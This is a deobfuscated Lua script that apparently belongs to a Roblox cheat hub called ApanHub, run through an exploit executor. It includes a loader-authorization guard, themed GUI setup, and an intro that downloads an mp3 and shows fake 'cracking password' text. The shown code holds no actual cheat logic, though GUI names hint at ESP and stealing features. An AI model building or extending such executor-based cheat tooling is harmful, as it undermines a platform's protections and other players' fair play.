-- Deobfuscated from a Kingmor-protected file by kingmor_deobf.py (static; nothing was executed).
-- Unit: km_0bacc968c119, single layer, image KMR3 1018679 bytes, 831 functions.
-- Names are made up: aN = parameter, vN = local, tN = temporary, fn_X = closure X in the image.

-- ===== chunk 1 (guard: the script stops unless this returns true) =====
local chunk1 = function(...)
    local v1 = function(b1) -- [fn_1_1]
        pcall(function() -- [fn_1_1_1]
            local x1 = game:GetService("Players").LocalPlayer
            if x1 then
                x1:Kick("[Kingmor] " .. tostring(b1))
            end
        end)
    end
    local v2 = nil
    pcall(function() -- [fn_1_2]
        if type(getgenv) == "function" then
            local w1 = getgenv()
            if type(w1) == "table" then
                v2 = w1["_KM_AUTH"]
            end
        end
    end)
    if type(v2) ~= "table" then
        pcall(function() -- [fn_1_3]
            if type(_G) == "table" then
                v2 = _G["_KM_AUTH"]
            end
        end)
    end
    if (type(v2) ~= "table") or (v2.ok ~= true) then
        v1("Unauthorized execution — use the official Kingmor loader")
        return false
    end
    local v3 = "0bacc968c11988"
    if v3 ~= "" then
        local v4 = tostring((v2.sid or v2.scriptId) or "")
        if v4 ~= v3 then
            v1("Loader script mismatch — this build is bound to another script" .. " id")
            return false
        end
    end
    if (((type(v2.t) ~= "number") or (type(v2.policy) ~= "number")) or (v2.policy < 26)) or (type(v2.check) ~= "function") then
        v1("Loader out of date — copy the current loader and rejoin")
        return false
    end
    local v4, v5, v6 = pcall(v2.check)
    if (not v4) or (v5 ~= true) then
        v1(tostring(v6 or "Authorization required — use the official Kingmor loader"))
        return false
    end
    return true
end

-- ===== chunk 2 (main) =====
local chunk2 = function(...)
    local v1 = game:GetService("Players")
    local v2 = game:GetService("UserInputService")
    local v3 = v1.LocalPlayer
    local v4 = {}
    v4.THEMES = {Noir = {BG = Color3.fromRGB(16, 16, 18), PANEL = Color3.fromRGB(26, 26, 30), LINE = Color3.fromRGB(54, 54, 60), ACCENT = Color3.fromRGB(112, 112, 122), ACCENT_D = Color3.fromRGB(64, 64, 72), TEXT = Color3.fromRGB(236, 236, 240), TEXT_D = Color3.fromRGB(146, 146, 156), BLUE = Color3.fromRGB(210, 210, 220), BLUE_D = Color3.fromRGB(10, 10, 12), ESP = Color3.fromRGB(235, 235, 245)}, Azure = {BG = Color3.fromRGB(12, 15, 22), PANEL = Color3.fromRGB(20, 26, 38), LINE = Color3.fromRGB(44, 58, 84), ACCENT = Color3.fromRGB(90, 140, 220), ACCENT_D = Color3.fromRGB(40, 70, 125), TEXT = Color3.fromRGB(232, 238, 248), TEXT_D = Color3.fromRGB(136, 150, 176), BLUE = Color3.fromRGB(150, 196, 255), BLUE_D = Color3.fromRGB(8, 11, 18), ESP = Color3.fromRGB(70, 130, 255)}, Violet = {BG = Color3.fromRGB(16, 12, 24), PANEL = Color3.fromRGB(26, 20, 40), LINE = Color3.fromRGB(60, 46, 92), ACCENT = Color3.fromRGB(150, 100, 225), ACCENT_D = Color3.fromRGB(82, 52, 140), TEXT = Color3.fromRGB(240, 234, 250), TEXT_D = Color3.fromRGB(152, 140, 176), BLUE = Color3.fromRGB(200, 160, 255), BLUE_D = Color3.fromRGB(10, 8, 16), ESP = Color3.fromRGB(170, 90, 255)}, Emerald = {BG = Color3.fromRGB(11, 18, 15), PANEL = Color3.fromRGB(18, 30, 24), LINE = Color3.fromRGB(40, 70, 56), ACCENT = Color3.fromRGB(70, 190, 130), ACCENT_D = Color3.fromRGB(36, 102, 70), TEXT = Color3.fromRGB(232, 246, 238), TEXT_D = Color3.fromRGB(132, 160, 144), BLUE = Color3.fromRGB(130, 230, 175), BLUE_D = Color3.fromRGB(7, 12, 10), ESP = Color3.fromRGB(60, 230, 120)}, Crimson = {BG = Color3.fromRGB(20, 12, 13), PANEL = Color3.fromRGB(34, 20, 22), LINE = Color3.fromRGB(82, 44, 48), ACCENT = Color3.fromRGB(220, 80, 90), ACCENT_D = Color3.fromRGB(130, 40, 48), TEXT = Color3.fromRGB(250, 234, 236), TEXT_D = Color3.fromRGB(176, 140, 144), BLUE = Color3.fromRGB(255, 130, 140), BLUE_D = Color3.fromRGB(14, 8, 9), ESP = Color3.fromRGB(255, 60, 75)}}
    v4.ORDER = {"Noir", "Azure", "Violet", "Emerald", "Crimson"}
    v4.BG_ORDER = {"hands", "eyes", "blue", "green", "purple", "red"}
    v4.DIM = {0.62, 0.44, 0.24}
    v4.DIM_NAMES = {"LIGHT", "MID", "DARK"}
    v4.saved = {}
    local v5, v6 = pcall(function() -- [fn_2_1]
        local w1 = "ApanHubTheme_" .. (tostring(v3.UserId) .. ".json")
        if (isfile and readfile) and isfile(w1) then
            return game:GetService("HttpService"):JSONDecode(readfile(w1))
        end
    end)
    if v5 and (type(v6) == "table") then
        v4.saved = v6
    end
    local v7 = v4.saved
    if (type(v7.theme) ~= "string") or (not v4.THEMES[v7.theme]) then
        v7.theme = "Noir"
    end
    local v8 = v7.bg == "off"
    for v12, v13 in ipairs(v4.BG_ORDER) do
        if not (v7.bg == v13) then
            continue
        end
        v8 = true
    end
    if not v8 then
        v7.bg = "hands"
    end
    if ((type(v7.dim) ~= "number") or (v7.dim < 1)) or (v7.dim > 3) then
        v7.dim = 2
    end
    v7.dim = math.floor(v7.dim)
    if type(v7.font) ~= "string" then
        v7.font = nil
    end
    if v7.shine == nil then
        v7.shine = true
    end
    if v7.glass == nil then
        v7.glass = true
    end
    v4.themeName = v7.theme
    v4.fontName = "Default"
    local v5 = v4.THEMES[v4.themeName].BG
    local v6 = v4.THEMES[v4.themeName].PANEL
    local v7 = v4.THEMES[v4.themeName].LINE
    local v8 = v4.THEMES[v4.themeName].ACCENT
    local v9 = v4.THEMES[v4.themeName].ACCENT_D
    local v10 = v4.THEMES[v4.themeName].TEXT
    local v11 = v4.THEMES[v4.themeName].TEXT_D
    local v12 = v4.THEMES[v4.themeName].BLUE
    local v13 = v4.THEMES[v4.themeName].BLUE_D
    local v14, v15 = 250, 350
    local v16 = 60
    local v17 = 48
    local v18 = 150
    local v19 = 36
    local v20 = 6
    if getgenv then
        getgenv().__ApanHubRun = (getgenv().__ApanHubRun or 0) + 1
    end
    local v21 = v3:WaitForChild("PlayerGui")
    for v25, v26 in ipairs({"ApanHub", "ApanMobilePanel", "ApanIntro", "ApanhubIntro", "ApanStealBar", "ApanESPLine"}) do
        local v27 = v21:FindFirstChild(v26)
        if not (v27) then
            continue
        end
        pcall(function() -- [fn_2_2]
            v27:Destroy()
        end)
    end
    local v21 = Instance.new("ScreenGui")
    v21.Name = "ApanHub"
    v21.ResetOnSpawn = false
    v21.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    v21.Parent = v3:WaitForChild("PlayerGui")
    local v22 = Instance.new("Frame")
    v22.Name = "Main"
    v22.Size = UDim2.new(0, v14, 0, v15)
    v22.Position = UDim2.new(0, 20, 0.5, (-v15) / 2)
    v22.BackgroundColor3 = v5
    v22.BorderSizePixel = 0
    v22.ClipsDescendants = true
    v22.Parent = v21
    local v23 = Instance.new("UICorner", v22)
    v23.CornerRadius = UDim.new(0, 12)
    local v24 = Instance.new("UIStroke", v22)
    v24.Color = v8
    v24.Thickness = 3
    v24.Transparency = 0.05
    v4.BG_DATA = {hands = [[<25663-byte string, saved as embedded/embedded_01.jpg.b64, sha256 70b5ee44ce1b6790>]], eyes = [[<7511-byte string, saved as embedded/embedded_02.jpg.b64, sha256 955d75199a5d4fa2>]], blue = [[<20200-byte string, saved as embedded/embedded_03.jpg.b64, sha256 fe1a88dfe58552a4>]], green = [[<46654-byte string, saved as embedded/embedded_04.jpg.b64, sha256 52f1a3a03a5a3e44>]], purple = [[<31117-byte string, saved as embedded/embedded_05.jpg.b64, sha256 ac94a2021b3683bf>]], red = [[<30300-byte string, saved as embedded/embedded_06.jpg.b64, sha256 576b2b6d18f22fb6>]]}
    local v25 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    local v26 = function(b1) -- [fn_2_3]
        local w2 = {}
        local w3
        local w4
        local w5
        local w6
        for w3 = 1, #v25 do
            w2[string.byte(v25, w3)] = w3 - 1
        end
        local w3, w4 = {}, 0
        local w5, w6 = 0, 0
        local w7
        local w8
        local w9
        local w10
        for w7 = 1, #b1 do
            local w11 = w2[string.byte(b1, w7)]
            if not (w11) then
                continue
            end
            w5 = (w5 * 64) + w11
            w6 = w6 + 6
            if w6 >= 8 then
                w6 = w6 - 8
                local w12 = math.floor(w5 / (2 ^ w6))
                w5 = w5 % (2 ^ w6)
                w4 = w4 + 1
                w3[w4] = string.char(w12)
            end
        end
        return table.concat(w3)
    end
    local v27 = {MP3_URL = "https://cdn.dbimg.app/vR7kTe0N.mp3", DURATION = 60, VOLUME = 1, SKIP_GAP = 0.4, TEXT = "APANHUB", GIF_FPS = 14, BEATS = {}}
    local v28 = {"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", [[<3712-byte string, saved as embedded/embedded_07.txt, sha256 fd93cc3123fbd1ae>]], [[<3840-byte string, saved as embedded/embedded_08.txt, sha256 b31a657f70f6824c>]], [[<3696-byte string, saved as embedded/embedded_09.txt, sha256 4451df3196b00d68>]], [[<3656-byte string, saved as embedded/embedded_10.txt, sha256 2dbd57f17836c505>]], [[<3824-byte string, saved as embedded/embedded_11.txt, sha256 8830ce56b0dde099>]], [[<3788-byte string, saved as embedded/embedded_12.txt, sha256 10fdbc7e0be0d9f0>]], [[<3752-byte string, saved as embedded/embedded_13.txt, sha256 dffc8e28658383e5>]], [[<3732-byte string, saved as embedded/embedded_14.txt, sha256 4984173f125c30ce>]], [[<3744-byte string, saved as embedded/embedded_15.txt, sha256 fd8b40509f77c6a6>]], [[<3752-byte string, saved as embedded/embedded_16.txt, sha256 3afa783e80e503c8>]], [[<3796-byte string, saved as embedded/embedded_17.txt, sha256 c1a8a4302c69c69c>]], [[<3840-byte string, saved as embedded/embedded_18.txt, sha256 c3a357af8055251a>]]}
    local v29 = function() -- [fn_2_4]
        v21.Enabled = true
        task.delay(0.3, function() -- [fn_2_4_1]
            if v4.onMenuShown then
                pcall(v4.onMenuShown)
            end
        end)
    end
    v21.Enabled = false
    task.delay(v27.DURATION + 6, function() -- [fn_2_5]
        if v21.Parent and (not v21.Enabled) then
            v29()
        end
    end)
    local v30 = game:GetService("TweenService")
    local v31 = game:GetService("UserInputService")
    local v32 = game:GetService("RunService")
    local v33 = game:GetService("Players")
    local v34 = v33.LocalPlayer
    local v35 = v3:WaitForChild("PlayerGui")
    pcall(function() -- [fn_2_6]
        if v35:FindFirstChild("ApanhubIntro") then
            v35.ApanhubIntro:Destroy()
        end
    end)
    local v36 = Instance.new("ScreenGui")
    v36.Name = "ApanhubIntro"
    v36.IgnoreGuiInset = true
    v36.ResetOnSpawn = false
    v36.DisplayOrder = 999999
    v36.Parent = v35
    local v37 = Instance.new("Frame", v36)
    v37.Size = UDim2.fromScale(1, 1)
    v37.BackgroundColor3 = Color3.new(0, 0, 0)
    v37.BorderSizePixel = 0
    v37.ZIndex = 1
    local v38 = Instance.new("Frame", v36)
    v38.Size = UDim2.fromScale(1, 1)
    v38.BackgroundColor3 = Color3.new(1, 1, 1)
    v38.BackgroundTransparency = 1
    v38.BorderSizePixel = 0
    v38.ZIndex = 50
    local v39 = Instance.new("ImageLabel", v36)
    v39.AnchorPoint = Vector2.new(0.5, 0.5)
    v39.Position = UDim2.fromScale(0.5, 0.5)
    v39.Size = UDim2.fromScale(1, 1)
    v39.ScaleType = Enum.ScaleType.Crop
    v39.BackgroundTransparency = 1
    v39.ImageTransparency = 1
    v39.ImageColor3 = Color3.new(1, 1, 1)
    v39.ZIndex = 5
    local v40 = Instance.new("TextLabel", v36)
    v40.AnchorPoint = Vector2.new(0.5, 0.5)
    v40.Position = UDim2.fromScale(0.5, 0.5)
    v40.Size = UDim2.fromScale(0.9, 0.14)
    v40.BackgroundTransparency = 1
    v40.Font = Enum.Font.FredokaOne
    v40.TextScaled = true
    v40.TextColor3 = Color3.new(1, 1, 1)
    v40.Text = ""
    v40.TextStrokeTransparency = 1
    v40.ZIndex = 10
    local v41 = Instance.new("UIStroke", v40)
    v41.Color = Color3.new(0, 0, 0)
    v41.Thickness = 4
    v41.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    local v42 = Instance.new("TextLabel", v36)
    v42.AnchorPoint = Vector2.new(0.5, 0.5)
    v42.Position = UDim2.fromScale(0.5, 0.6)
    v42.Size = UDim2.fromScale(0.9, 0.04)
    v42.BackgroundTransparency = 1
    v42.Font = Enum.Font.FredokaOne
    v42.TextScaled = true
    v42.TextColor3 = Color3.fromRGB(190, 190, 190)
    v42.Text = ""
    v42.TextStrokeTransparency = 0.3
    v42.ZIndex = 10
    local v43 = Instance.new("TextLabel", v36)
    v43.Position = UDim2.fromScale(0.03, 0.04)
    v43.Size = UDim2.fromScale(0.6, 0.3)
    v43.BackgroundTransparency = 1
    v43.Font = Enum.Font.Code
    v43.TextSize = 14
    v43.TextColor3 = Color3.fromRGB(220, 220, 220)
    v43.TextXAlignment = Enum.TextXAlignment.Left
    v43.TextYAlignment = Enum.TextYAlignment.Top
    v43.Text = ""
    v43.TextStrokeTransparency = 0.3
    v43.ZIndex = 10
    local v44 = Instance.new("Frame", v36)
    v44.AnchorPoint = Vector2.new(0.5, 1)
    v44.Position = UDim2.fromScale(0.5, 0.93)
    v44.Size = UDim2.fromScale(0.5, 0.006)
    v44.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
    v44.BorderSizePixel = 0
    v44.ZIndex = 10
    local v45 = Instance.new("Frame", v44)
    v45.Size = UDim2.fromScale(0, 1)
    v45.BackgroundColor3 = Color3.new(1, 1, 1)
    v45.BorderSizePixel = 0
    v45.ZIndex = 11
    local v46 = Instance.new("TextLabel", v36)
    v46.AnchorPoint = Vector2.new(0.5, 1)
    v46.Position = UDim2.fromScale(0.5, 0.98)
    v46.Size = UDim2.fromScale(0.4, 0.035)
    v46.BackgroundTransparency = 1
    v46.Font = Enum.Font.Code
    v46.TextScaled = true
    v46.TextColor3 = Color3.fromRGB(150, 150, 150)
    v46.Text = "tap 2x to skip"
    v46.ZIndex = 12
    local v47 = function(b1, b2) -- [fn_2_7]
        local w3, w4 = pcall(function() -- [fn_2_7_1]
            writefile(b2, game:HttpGet(b1))
            return (getcustomasset or getsynasset)(b2)
        end)
        return (w3 and w4) or nil
    end
    local v48 = Instance.new("Sound")
    v48.Name = "ApanhubIntroSound"
    v48.Volume = v27.VOLUME
    v48.Looped = false
    v48.Parent = v36
    task.spawn(function() -- [fn_2_8]
        local w1 = v47(v27.MP3_URL, "apanhub_intro.mp3")
        if w1 then
            v48.SoundId = w1
            v48:Play()
        end
    end)
    local v49 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    local v50 = {}
    local v51
    local v52
    local v53
    local v54
    for v51 = 1, 64 do
        v50[v49:byte(v51)] = v51 - 1
    end
    local v51 = function(b1) -- [fn_2_9]
        local w2, w3, w4, w5 = {}, 0, 0, 0
        local w6
        local w7
        local w8
        local w9
        for w6 = 1, #b1 do
            local w10 = v50[b1:byte(w6)]
            if not (w10) then
                continue
            end
            w4 = (w4 * 64) + w10
            w5 = w5 + 6
            if w5 >= 8 then
                w5 = w5 - 8
                local w11 = 2 ^ w5
                local w12 = math.floor(w4 / w11)
                w4 = w4 - (w12 * w11)
                w3 = w3 + 1
                w2[w3] = string.char(w12)
            end
        end
        return table.concat(w2)
    end
    local v52 = {}
    task.spawn(function() -- [fn_2_10]
        for w4, w5 in ipairs(v28) do
            local w6, w7 = pcall(function() -- [fn_2_10_1]
                local x1 = "apanhub_f" .. (w4 .. ".png")
                writefile(x1, v51(w5))
                return (getcustomasset or getsynasset)(x1)
            end)
            if w6 and w7 then
                v52[(#v52) + 1] = w7
            end
            if not ((w4 % 2) == 0) then
                continue
            end
            task.wait()
        end
    end)
    local v53 = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*<>?/\\|[]{}=+-_"
    local v54 = function() -- [fn_2_11]
        local w1 = math.random(1, #v53)
        return v53:sub(w1, w1)
    end
    local v55 = function(b1, b2) -- [fn_2_12]
        local w3 = ""
        local w4
        local w5
        local w6
        local w7
        for w4 = 1, #b1 do
            if w4 <= b2 then
                w3 = w3 .. b1:sub(w4, w4)
                continue
            end
            w3 = w3 .. v54()
        end
        return w3
    end
    local v56, v57 = false, false
    local v58 = os.clock()
    local v59 = {}
    local v60 = function() -- [fn_2_13]
        if v56 then
            return
        end
        v56 = true
        for w4, w5 in ipairs(v59) do
            pcall(function() -- [fn_2_13_1]
                w5:Disconnect()
            end)
        end
        pcall(function() -- [fn_2_13_2]
            v30:Create(v48, TweenInfo.new(0.6), {Volume = 0}):Play()
        end)
        for w4, w5 in ipairs(v36:GetDescendants()) do
            if w5:IsA("TextLabel") then
                v30:Create(w5, TweenInfo.new(0.6), {TextTransparency = 1}):Play()
                continue
            end
            if w5:IsA("UIStroke") then
                v30:Create(w5, TweenInfo.new(0.6), {Transparency = 1}):Play()
                continue
            end
            if w5:IsA("ImageLabel") then
                v30:Create(w5, TweenInfo.new(0.6), {ImageTransparency = 1}):Play()
                continue
            end
            if not (w5:IsA("Frame")) then
                continue
            end
            v30:Create(w5, TweenInfo.new(0.6), {BackgroundTransparency = 1}):Play()
        end
        task.wait(0.7)
        pcall(function() -- [fn_2_13_3]
            v48:Stop()
        end)
        v36:Destroy()
        task.spawn(v29)
    end
    local v61 = 0
    table.insert(v59, v31.InputBegan:Connect(function(b1) -- [fn_2_14]
        if v56 then
            return
        end
        if (b1.UserInputType == Enum.UserInputType.Touch) or (b1.UserInputType == Enum.UserInputType.MouseButton1) then
            local w2 = os.clock()
            if (w2 - v61) <= v27.SKIP_GAP then
                v57 = true
                v46.Text = "skipping..."
                task.spawn(v60)
            end
            v61 = w2
        end
    end))
    local v62 = function() -- [fn_2_15]
        v38.BackgroundTransparency = 0.8
        v30:Create(v38, TweenInfo.new(0.25), {BackgroundTransparency = 1}):Play()
        local w1 = v40.Position
        v40.Position = w1 + UDim2.fromOffset(math.random(-8, 8), math.random(-4, 4))
        task.delay(0.05, function() -- [fn_2_15_1]
            v40.Position = w1
        end)
    end
    local v63 = 1
    table.insert(v59, v32.RenderStepped:Connect(function() -- [fn_2_16]
        if v56 then
            return
        end
        local w1 = os.clock() - v58
        v45.Size = UDim2.fromScale(math.clamp(w1 / v27.DURATION, 0, 1), 1)
        v46.TextTransparency = 0.35 + (0.35 * math.sin(w1 * 4))
        local w2 = v27.BEATS[v63]
        if w2 and (w1 >= w2) then
            v63 = v63 + 1
            v62()
        end
    end))
    task.spawn(function() -- [fn_2_17]
        local w1 = 1
        while not v56 do
            if (#v52) > 0 then
                v39.Image = v52[w1]
                w1 = (w1 % (#v52)) + 1
            end
            task.wait(1 / v27.GIF_FPS)
        end
    end)
    local v64 = {"> initializing apanhub core...", "> bypassing firewall [########--] 82%", "> injecting payload...", "> brute-forcing password hash", "> handshake established", "> decrypting modules...", "> scanning open ports...", "> cracking admin password...", "> access level: ROOT"}
    local v65 = function(b1) -- [fn_2_18]
        while (not v56) and ((os.clock() - v58) < b1) do
            task.wait()
        end
        return not v56
    end
    task.spawn(function() -- [fn_2_19]
        if not v65(1) then
            return
        end
        v30:Create(v39, TweenInfo.new(2), {ImageTransparency = 0.15}):Play()
        local w1 = v27.TEXT
        local w2, w3, w4 = {}, 1, os.clock()
        local w5 = os.clock() + (math.random(30, 50) / 10)
        while (not v56) and ((os.clock() - v58) < 57) do
            if (os.clock() - w4) >= 1.8 then
                table.insert(w2, v64[((w3 - 1) % (#v64)) + 1])
                if (#w2) > 8 then
                    table.remove(w2, 1)
                end
                v43.Text = table.concat(w2, "\n")
                w3 = w3 + 1
                w4 = os.clock()
            end
            if os.clock() >= w5 then
                local w6
                local w7
                local w8
                local w9
                for w6 = 1, #w1 do
                    v40.Text = v55(w1, w6)
                    task.wait(0.04)
                end
                v40.Text = w1
                v42.Text = "ACCESS GRANTED"
                v62()
                local w6 = os.clock() + 1
                while (not v56) and (os.clock() < w6) do
                    task.wait()
                end
                w5 = os.clock() + (math.random(30, 50) / 10)
            else
                v40.Text = v55(w1, 0)
                v42.Text = "cracking password... " .. v55("XXXXXXXX", 0)
                task.wait(0.05)
            end
        end
        if v56 then
            return
        end
        v40.Text = w1
        v42.Text = "loading apanhub..."
        v62()
        if not v65(v27.DURATION) then
            return
        end
        v60()
    end)
    local v27 = Instance.new("ImageLabel")
    v27.Name = "Background"
